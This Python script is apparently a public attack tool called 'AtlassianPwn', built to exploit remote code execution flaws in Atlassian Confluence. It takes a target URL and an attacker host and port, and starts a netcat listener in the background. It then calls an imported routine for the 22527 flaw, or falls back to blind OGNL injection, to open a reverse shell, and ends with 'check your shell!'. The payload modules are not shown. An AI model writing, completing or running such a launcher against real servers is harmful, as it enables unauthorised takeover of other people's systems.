#!/usr/bin/env python3
import argparse, os, requests
requests.packages.urllib3.disable_warnings()

from colorama import Fore, init
init(autoreset=True)

print(Fore.CYAN + r"""
 █████╗ ████████╗██╗      █████╗ ███████╗███████╗██╗ █████╗ ███╗   ██╗██████╗ ██╗    ██╗███╗   ██╗
██╔══██╗╚══██╔══╝██║     ██╔══██╗██╔════╝██╔════╝██║██╔══██╗████╗  ██║██╔══██╗██║    ██║████╗  ██║
███████║   ██║   ██║     ███████║███████╗███████╗██║███████║██╔██╗ ██║██████╔╝██║ █╗ ██║██╔██╗ ██║
██╔══██║   ██║   ██║     ██╔══██║╚════██║╚════██║██║██╔══██║██║╚██╗██║██╔═══╝ ██║███╗██║██║╚██╗██║
██║  ██║   ██║   ███████╗██║  ██║███████║███████║██║██║  ██║██║ ╚████║██║     ╚███╔███╔╝██║ ╚████║
╚═╝  ╚═╝   ╚═╝   ╚══════╝╚═╝  ╚═╝╚══════╝╚══════╝╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝╚═╝      ╚══╝╚══╝ ╚═╝  ╚═══╝
                          Confluence/Jira RCE Auto-Chain 2023-2025
                                        by mylo – 2025
""")

parser = argparse.ArgumentParser(description="AtlassianPwn – Confluence RCE auto-exploit")
parser.add_argument("--url", required=True)
parser.add_argument("--lhost", required=True)
parser.add_argument("--lport", type=int, default=4444)
args = parser.parse_args()

print(f"{Fore.YELLOW}[+] Target → {args.url}")
print(f"{Fore.YELLOW}[+] LHOST  → {args.lhost}:{args.lport}\n")

os.system(f"nc -lvnp {args.lport} > /dev/null 2>&1 &")

from modules.confluence_rce import check_version, exploit_22527, ognl_injection

if check_version(args.url):
    exploit_22527(args.url, args.lhost, args.lport)
else:
    print(f"{Fore.YELLOW}[*] Trying blind OGNL injection...{Fore.RESET}")
    ognl_injection(args.url, args.lhost, args.lport)

print(f"\n{Fore.RED}[+] AtlassianPwn finished – check your shell!{Fore.RESET}")
